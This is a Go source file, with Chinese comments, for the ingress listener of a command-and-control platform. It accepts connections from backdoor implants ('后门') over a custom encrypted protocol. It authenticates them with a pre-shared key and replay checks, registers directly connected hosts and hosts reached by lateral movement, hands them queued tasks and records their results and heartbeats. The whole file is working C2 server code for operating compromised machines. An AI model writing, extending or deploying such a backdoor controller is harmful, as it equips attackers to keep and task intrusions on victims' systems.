package main

import (
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"runtime/debug"
	"strings"
	"sync"
	"time"

	"xuantong/tcpproto"
)

// 数据面接入的护栏。
const (
	// defaultIngressListen 是 XTLP 的缺省监听地址。
	defaultIngressListen = "0.0.0.0:27901"
	// handshakeTimeout 是握手阶段的读超时：未在此时限内完成握手的连接一律断开，
	// 避免半开连接堆积。
	handshakeTimeout = 15 * time.Second
	// maxSessionsDefault 是并发会话上限的缺省值（<=0 视为不限制，这里是保底值）。
	maxSessionsDefault = 256
	// idleGrace 是在线窗口之外再给的宽限：超过「窗口 + 宽限」没有任何帧才断开。
	idleGrace = 30 * time.Second
	// writeTimeout 是单帧写超时：对端不读时不能把会话协程挂死。
	writeTimeout = 30 * time.Second
)

// ingressServer 是 XTLP/1 数据面接入循环：监听 → 握手 → 心跳 → 派发 → 回写。
type ingressServer struct {
	led        *ledger
	psk        []byte
	listenAddr string
	allowFrom  []*net.IPNet
	maxSession int

	// replay 是握手 nonce_c 的重放缓存。
	//
	// 时间戳窗口只挡陈旧重放；抓到一次握手后在 ±300 秒内原样重放，会把真实
	// 后门顶下线。记住近期见过的 nonce_c 就能识别这种重放（见
	// tcpproto/replay.go）。
	replay *tcpproto.ReplayCache

	// onHostOnline 是主机上线回调：横向链路用它把叶子主机绑定到链路
	// （直连主机不走这条路径，remote 不带 lateral: 前缀）。
	onHostOnline func(beaconID, remote string)

	// parentIPOf 是横向叶子出口 IP 的解析器：输入 link_id，返回该链路父级主机
	// 的出口 IP（装配期接 service.lateralParentIP）。未启用横向链路时为 nil。
	//
	// 叶子主机的 remote_ip 必须取**父级的出口 IP**，不能取连接标识
	// lateral:<link_id>——平台内置监听器就是这么做的（lateral/manager.go
	// ApplyHost: info.RemoteIp = parent.RemoteIp），前端「出口 IP」一栏会原样
	// 展示它。
	parentIPOf func(linkID string) string

	mu     sync.Mutex
	ln     net.Listener
	conns  map[net.Conn]struct{}
	closed bool
	wg     sync.WaitGroup
}

// newIngressServer 装配接入服务（不监听）。
func newIngressServer(led *ledger, cfg *businessConfig) (*ingressServer, error) {
	psk, err := tcpproto.ParsePSK(cfg.PSK)
	if err != nil {
		return nil, fmt.Errorf("PSK 非法：%w", err)
	}
	nets, err := parseAllowFrom(cfg.AllowFrom)
	if err != nil {
		return nil, err
	}
	limit := cfg.MaxSessions
	if limit <= 0 {
		limit = maxSessionsDefault
	}
	addr := strings.TrimSpace(cfg.Listen)
	if addr == "" {
		addr = defaultIngressListen
	}
	return &ingressServer{
		led: led, psk: psk, listenAddr: addr, allowFrom: nets,
		maxSession: limit, conns: make(map[net.Conn]struct{}),
		replay: tcpproto.NewReplayCache(tcpproto.HandshakeSkew),
	}, nil
}

// parseAllowFrom 解析对端白名单（IP 或 CIDR）。
func parseAllowFrom(items []string) ([]*net.IPNet, error) {
	out := make([]*net.IPNet, 0, len(items))
	for _, item := range items {
		item = strings.TrimSpace(item)
		if item == "" {
			continue
		}
		if strings.Contains(item, "/") {
			_, n, err := net.ParseCIDR(item)
			if err != nil {
				return nil, fmt.Errorf("白名单条目 %q 不是合法 CIDR：%w", item, err)
			}
			out = append(out, n)
			continue
		}
		ip := net.ParseIP(item)
		if ip == nil {
			return nil, fmt.Errorf("白名单条目 %q 不是合法 IP", item)
		}
		bits := 32
		if ip.To4() == nil {
			bits = 128
		}
		out = append(out, &net.IPNet{IP: ip, Mask: net.CIDRMask(bits, bits)})
	}
	return out, nil
}

// allowed 判断对端是否在白名单内（白名单为空表示不限制）。
func (s *ingressServer) allowed(remote net.Addr) bool {
	if len(s.allowFrom) == 0 {
		return true
	}
	host := remoteHost(remote)
	ip := net.ParseIP(host)
	if ip == nil {
		return false
	}
	for _, n := range s.allowFrom {
		if n.Contains(ip) {
			return true
		}
	}
	return false
}

// remoteHost 取出对端的 IP 文本（去掉 zone 与端口）。
func remoteHost(addr net.Addr) string {
	if addr == nil {
		return ""
	}
	host, _, err := net.SplitHostPort(addr.String())
	if err != nil {
		return addr.String()
	}
	if i := strings.IndexByte(host, '%'); i >= 0 {
		host = host[:i]
	}
	return host
}

// remoteIPOf 计算主机对外展示的出口 IP（HostInfoMsg.remote_ip）。
//
// 口径与平台内置监听器一致：
//   - 直连主机：节点看到的对端 IP（后门自报的一律不采信）；
//   - 横向叶子：父级主机的出口 IP——父级自己也是叶子时逐级向上继承，最终得到
//     根出口的 IP。
//
// 解析不到返回空串，由调用方保留后门自报值（通常是 "none"）。
func (s *ingressServer) remoteIPOf(remote string) string {
	linkID, lateral := strings.CutPrefix(remote, lateralRemotePrefix)
	if !lateral {
		return remote
	}
	if s.parentIPOf == nil {
		return ""
	}
	return strings.TrimSpace(s.parentIPOf(linkID))
}

// start 绑定端口并进入接受循环。
func (s *ingressServer) start() error {
	ln, err := net.Listen("tcp", s.listenAddr)
	if err != nil {
		return fmt.Errorf("数据面监听 %s 失败：%w", s.listenAddr, err)
	}
	s.mu.Lock()
	s.ln = ln
	s.mu.Unlock()
	s.wg.Add(1)
	go s.acceptLoop(ln)
	return nil
}

// addr 返回实际监听地址（:0 端口时用得上）。
func (s *ingressServer) addr() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.ln == nil {
		return s.listenAddr
	}
	return s.ln.Addr().String()
}

// sessionCount 返回当前数据面连接数。
func (s *ingressServer) sessionCount() int {
	s.mu.Lock()
	defer s.mu.Unlock()
	return len(s.conns)
}

// close 停止接受新连接并断开现有连接。
func (s *ingressServer) close() error {
	s.mu.Lock()
	s.closed = true
	if s.ln != nil {
		_ = s.ln.Close()
	}
	conns := make([]net.Conn, 0, len(s.conns))
	for c := range s.conns {
		conns = append(conns, c)
	}
	s.mu.Unlock()
	for _, c := range conns {
		_ = c.Close()
	}
	s.wg.Wait()
	return nil
}

// acceptLoop 逐连接起处理协程。
func (s *ingressServer) acceptLoop(ln net.Listener) {
	defer s.wg.Done()
	for {
		conn, err := ln.Accept()
		if err != nil {
			s.mu.Lock()
			closed := s.closed
			s.mu.Unlock()
			if closed {
				return
			}
			// 单次 Accept 失败（如 fd 耗尽）不该让数据面停摆。
			log.Printf("数据面接受连接失败：%v", err)
			time.Sleep(100 * time.Millisecond)
			continue
		}
		if !s.allowed(conn.RemoteAddr()) {
			log.Printf("拒绝白名单之外的连接：%s", conn.RemoteAddr())
			_ = conn.Close()
			continue
		}
		if !s.track(conn) {
			_ = tcpproto.WritePlainFrame(conn, tcpproto.FrameError, mustErrorBody(tcpproto.ErrCodeBusy, "会话数已达上限"))
			_ = conn.Close()
			continue
		}
		s.wg.Add(1)
		go func() {
			defer s.wg.Done()
			s.handle(conn)
			s.untrack(conn)
			_ = conn.Close()
		}()
	}
}

// track 登记连接，超出上限返回 false。
func (s *ingressServer) track(conn net.Conn) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	if len(s.conns) >= s.maxSession {
		return false
	}
	s.conns[conn] = struct{}{}
	return true
}

// untrack 注销连接。
func (s *ingressServer) untrack(conn net.Conn) {
	s.mu.Lock()
	defer s.mu.Unlock()
	delete(s.conns, conn)
}

// mustErrorBody 构造明文错误帧 body（编码失败时退化为空 body）。
func mustErrorBody(code uint8, msg string) []byte {
	body, err := tcpproto.ProtoError{Code: code, Msg: msg}.Encode()
	if err != nil {
		return nil
	}
	return body
}

// handle 处理一条后门连接（直连）：握手 → 会话循环 → 清理。
func (s *ingressServer) handle(conn net.Conn) {
	s.serveConn(conn, remoteHost(conn.RemoteAddr()))
}

// serveConn 是握手与会话循环本体。
//
// remote 是对端标识：直连是 IP，横向是 lateral:<link_id>。两者走**完全相同**的
// 会话处理——叶子主机的任务队列、结果回写、在线判定与直连主机一致，横向只是
// 换了条路进来。
func (s *ingressServer) serveConn(conn net.Conn, remote string) {
	// 单连接 panic 只影响这条连接，不得带走节点进程。
	defer func() {
		if p := recover(); p != nil {
			log.Printf("数据面连接处理 panic（%s）：%v\n%s", remote, p, debug.Stack())
		}
	}()

	_ = conn.SetDeadline(time.Now().Add(handshakeTimeout))

	typ, payload, err := tcpproto.ReadPlainFrame(conn)
	if err != nil {
		log.Printf("握手失败（%s）：读取首帧失败：%v", remote, err)
		return
	}
	if typ != tcpproto.FrameHello {
		log.Printf("握手失败（%s）：首帧不是 HELLO（%s）", remote, typ)
		_ = tcpproto.WritePlainFrame(conn, tcpproto.FrameError, mustErrorBody(tcpproto.ErrCodeProtocol, "首帧必须是 HELLO"))
		return
	}
	hello, err := tcpproto.ParseHello(s.psk, payload)
	if err != nil {
		// 不把具体原因回给对端：未通过认证的连接不该获得任何探测信息。
		log.Printf("握手失败（%s）：HELLO 校验失败", remote)
		_ = tcpproto.WritePlainFrame(conn, tcpproto.FrameError, mustErrorBody(tcpproto.ErrCodeAuth, "握手认证失败"))
		return
	}
	if !tcpproto.ValidTimestamp(hello.TS, time.Now()) {
		log.Printf("握手失败（%s）：时间戳超出窗口（%d）", remote, hello.TS)
		_ = tcpproto.WritePlainFrame(conn, tcpproto.FrameError, mustErrorBody(tcpproto.ErrCodeAuth, "握手时间戳超出允许窗口"))
		return
	}
	// 重放检测：同一个 nonce_c 出现两次就是重放（时间戳窗口只挡陈旧重放）。
	//
	// 错误回执与认证失败同码同文案：未认证的对端不该知道「这次是因为重放」
	// ——那本身就是一个可用于区分「抓到过握手」的信号。
	if s.replay != nil && !s.replay.Seen(hello.NonceC, time.Now()) {
		log.Printf("握手失败（%s）：nonce_c 重复（重放）", remote)
		_ = tcpproto.WritePlainFrame(conn, tcpproto.FrameError, mustErrorBody(tcpproto.ErrCodeAuth, "握手认证失败"))
		return
	}
	host, err := tcpproto.ParseHostInfo(hello.HostInfo)
	if err != nil || strings.TrimSpace(host.BeaconID) == "" {
		beaconID := strings.TrimSpace(hello.BeaconID)
		if beaconID == "" {
			log.Printf("握手失败（%s）：缺少 beacon_id", remote)
			_ = tcpproto.WritePlainFrame(conn, tcpproto.FrameError, mustErrorBody(tcpproto.ErrCodeProtocol, "缺少 beacon_id"))
			return
		}
		host = tcpproto.HostInfo{BeaconID: beaconID}
	}
	if host.BeaconID != hello.BeaconID {
		host.BeaconID = hello.BeaconID
	}
	// caps 以 HELLO 的字段为准（HostInfo.caps 与之应一致，不一致时取握手里的声明）。
	if hello.Caps != "" {
		host.Caps = hello.Caps
	}
	// 出口 IP 按平台口径由节点按连接确定，**不采信后门自报**（后门恒报 "none"）：
	//   - 直连主机：节点看到的对端 IP（平台 httplisten/v2.go:331）；
	//   - 横向叶子：父级主机的出口 IP（平台 lateral/manager.go:325-326）。
	// 解析不到时保留后门自报值——绝不把 lateral:<link_id> 写进这个面向操作员的
	// 字段（那会让主机详情页的「出口 IP」显示成一串内部标识）。
	if ip := s.remoteIPOf(remote); ip != "" {
		host.RemoteIP = ip
	}

	sessionID, err := tcpproto.NewSessionID()
	if err != nil {
		log.Printf("握手失败（%s）：生成会话标识失败：%v", remote, err)
		return
	}
	ack, err := tcpproto.NewHelloAck(sessionID, time.Now())
	if err != nil {
		log.Printf("握手失败（%s）：生成应答失败：%v", remote, err)
		return
	}
	ackBody, err := ack.Encode(s.psk, hello.NonceC)
	if err != nil {
		log.Printf("握手失败（%s）：编码应答失败：%v", remote, err)
		return
	}
	if err := tcpproto.WritePlainFrame(conn, tcpproto.FrameHelloAck, ackBody); err != nil {
		log.Printf("握手失败（%s）：发送应答失败：%v", remote, err)
		return
	}
	sess, err := tcpproto.NewSessionKeys(s.psk, hello.NonceC, ack.NonceS, tcpproto.SideListener)
	if err != nil {
		log.Printf("握手失败（%s）：派生会话密钥失败：%v", remote, err)
		return
	}

	now := time.Now()
	sleep := parseSleepSeconds(host.SleepTime)
	st := &session{id: sessionID, conn: conn, remote: remote, since: now, lastSeen: now, sleepSeconds: sleep}

	// 先摘旧会话，再登记新会话：upsertHost 会直接覆盖台账里的会话指针，
	// 事后再取旧会话就只会拿到新会话自己，旧连接顶不掉。
	old := s.led.upsertHost(host, st)
	s.led.bindSession(host.BeaconID, st)
	if s.onHostOnline != nil {
		s.onHostOnline(host.BeaconID, remote)
	}
	if old != nil && old.conn != nil && old.id != sessionID {
		// 同一 beacon_id 的新连接顶掉旧连接：旧连接通常是网络抖动后残留的半开。
		log.Printf("主机 %s 由会话 %s 重新上线，断开旧会话 %s", host.BeaconID, sessionID, old.id)
		_ = old.conn.Close()
	}
	log.Printf("后门上线：%s（%s，%s/%s，sleep=%ds，会话 %s）",
		host.BeaconID, remote, host.OsType, host.Cpu, sleep, sessionID)

	s.serveSession(conn, sess, st, host.BeaconID)
	s.led.clearSession(host.BeaconID, sessionID)
	s.led.markOffline(host.BeaconID)
	log.Printf("后门断开：%s（会话 %s）", host.BeaconID, sessionID)
}

// parseSleepSeconds 解析后门自报的心跳间隔，非法值取缺省。
func parseSleepSeconds(text string) int {
	v := 0
	for _, c := range strings.TrimSpace(text) {
		if c < '0' || c > '9' {
			return defaultSleepSeconds
		}
		v = v*10 + int(c-'0')
		if v > 86400 {
			return defaultSleepSeconds
		}
	}
	if v <= 0 {
		return defaultSleepSeconds
	}
	return v
}

// writeFrame 带写超时地写出一帧。
//
// 握手阶段用的 SetDeadline 同时设置了读与写两个超时；进入会话循环后读超时按心跳
// 窗口逐帧设置，写超时必须**单独**重置——否则握手期留下的 15 秒写超时会在十几秒
// 后把每一次回包都判成 i/o timeout，表现为「后门每 15 秒被踢一次」。
func writeFrame(conn net.Conn, proto *tcpproto.Session, typ tcpproto.FrameType, body []byte) error {
	if err := conn.SetWriteDeadline(time.Now().Add(writeTimeout)); err != nil {
		return err
	}
	return proto.Write(conn, typ, body)
}

// serveSession 是单条会话的帧循环：POLL 派发、RESULT 回写、PING 应答。
func (s *ingressServer) serveSession(conn net.Conn, proto *tcpproto.Session, st *session, beaconID string) {
	// 清掉握手期的写超时，之后每帧单独设置。
	_ = conn.SetWriteDeadline(time.Time{})
	for {
		// 读超时按在线窗口 + 宽限设置：超过这个时间没有任何帧，说明对端已死。
		_ = conn.SetReadDeadline(time.Now().Add(st.window() + idleGrace))
		// 会话内一律只收加密帧：明文帧（HELLO / HELLO_ACK / ERROR）在会话
		// 阶段没有认证，中间人注入即可打断会话（DoS）。会话内的错误走
		// FrameSessionError（加密）。
		typ, payload, err := proto.Read(conn, false)
		if err != nil {
			if !errors.Is(err, io.EOF) {
				log.Printf("会话 %s（%s）读取失败：%v", st.id, beaconID, err)
			}
			return
		}
		st.lastSeen = time.Now()

		switch typ {
		case tcpproto.FramePoll:
			poll, err := tcpproto.DecodePoll(payload)
			if err != nil {
				log.Printf("会话 %s：POLL 报文非法：%v", st.id, err)
				// 用**加密**错误帧告诉对端哪里不对：明文帧在会话阶段没有
				// 认证，中间人也能伪造一条来打断会话。
				_ = writeSessionError(conn, proto, tcpproto.ErrCodeProtocol, "POLL 报文非法")
				return
			}
			sleep := int(poll.Sleep)
			if sleep <= 0 {
				sleep = defaultSleepSeconds
			}
			if !s.led.touch(beaconID, st.id, sleep) {
				// 会话已被顶掉或主机被移除：安静退出。
				return
			}
			st.sleepSeconds = sleep
			ack := tcpproto.PollAck{Task: s.led.takeTask(beaconID)}
			if ack.Task != nil {
				log.Printf("派发任务：主机 %s，任务 %s（%s）", beaconID, ack.Task.ID, ack.Task.Type)
			}
			body, err := ack.Encode()
			if err != nil {
				log.Printf("会话 %s：编码任务应答失败：%v", st.id, err)
				return
			}
			if err := writeFrame(conn, proto, tcpproto.FramePollAck, body); err != nil {
				log.Printf("会话 %s：发送任务应答失败：%v", st.id, err)
				return
			}
		case tcpproto.FrameResult:
			res, err := tcpproto.DecodeResult(payload)
			if err != nil {
				log.Printf("会话 %s：结果报文非法：%v", st.id, err)
				return
			}
			code := s.led.writeResult(beaconID, res)
			if code != resultAccepted {
				log.Printf("会话 %s：结果未写入（code=%d，任务 %s）", st.id, code, res.TaskID)
			} else {
				log.Printf("结果回写：主机 %s，任务 %s（%d 字节，状态 %d）", beaconID, res.TaskID, len(res.Output), res.Status)
			}
			// 0x002 把 sleep 调大后，在线窗口要跟着变，否则主机会被误判离线。
			// 台账的 sleep_time / alive_time 也在这里立刻刷新：结果帧本身就是
			// 一次心跳证据，等下一次 POLL 才更新的话，操作员改完间隔后的一个
			// 心跳周期里看到的还是旧值。
			if res.Sleep > 0 {
				st.sleepSeconds = int(res.Sleep)
				_ = s.led.touch(beaconID, st.id, st.sleepSeconds)
			}
			ack := tcpproto.ResultAck{TaskID: res.TaskID, Token: res.Token, Code: code}
			body, err := ack.Encode()
			if err != nil {
				log.Printf("会话 %s：编码结果回执失败：%v", st.id, err)
				return
			}
			if err := writeFrame(conn, proto, tcpproto.FrameResultAck, body); err != nil {
				log.Printf("会话 %s：发送结果回执失败：%v", st.id, err)
				return
			}
		case tcpproto.FramePing:
			hb, err := tcpproto.DecodeHeartbeat(payload)
			if err != nil {
				log.Printf("会话 %s：心跳报文非法：%v", st.id, err)
				return
			}
			if hb.Sleep > 0 {
				st.sleepSeconds = int(hb.Sleep)
			}
			if !s.led.touch(beaconID, st.id, st.sleepSeconds) {
				return
			}
			pong, err := tcpproto.Heartbeat{TS: time.Now().Unix(), Sleep: uint16(st.sleepSeconds)}.Encode()
			if err != nil {
				return
			}
			if err := writeFrame(conn, proto, tcpproto.FramePong, pong); err != nil {
				return
			}
		case tcpproto.FrameSessionError:
			// 会话内的错误帧是**加密**的：中间人伪造不出来（改一个字节就
			// 解密失败），也不会因为注入一个错误帧把会话打死。
			pe, err := tcpproto.ReadError(payload)
			if err != nil {
				log.Printf("会话 %s：错误帧非法", st.id)
				return
			}
			log.Printf("会话 %s：对端报告错误（code=%d）：%s", st.id, pe.Code, tcpproto.Truncate(pe.Msg, 200))
			return
		case tcpproto.FrameError:
			// 明文 ERROR 只允许出现在握手阶段。会话中间收到它一律拒绝：
			// 未认证的明文帧能被中间人注入，用来打断会话（DoS）。
			log.Printf("会话 %s：收到未认证的明文错误帧，断开会话", st.id)
			return
		default:
			log.Printf("会话 %s：非预期帧类型 %s", st.id, typ)
			_ = writeSessionError(conn, proto, tcpproto.ErrCodeProtocol, "非预期帧类型")
			return
		}
	}
}

// writeSessionError 写出一条**加密**的会话内错误帧。
//
// 会话内的错误一律用加密帧：明文 ERROR 帧不带认证，中间人注入一条就能把
// 会话打死（DoS），而且他能从「对端报了错」这个信号推断出协议实现细节。
func writeSessionError(conn net.Conn, proto *tcpproto.Session, code uint8, msg string) error {
	if err := conn.SetWriteDeadline(time.Now().Add(writeTimeout)); err != nil {
		return err
	}
	return proto.WriteError(conn, tcpproto.ProtoError{Code: code, Msg: msg})
}
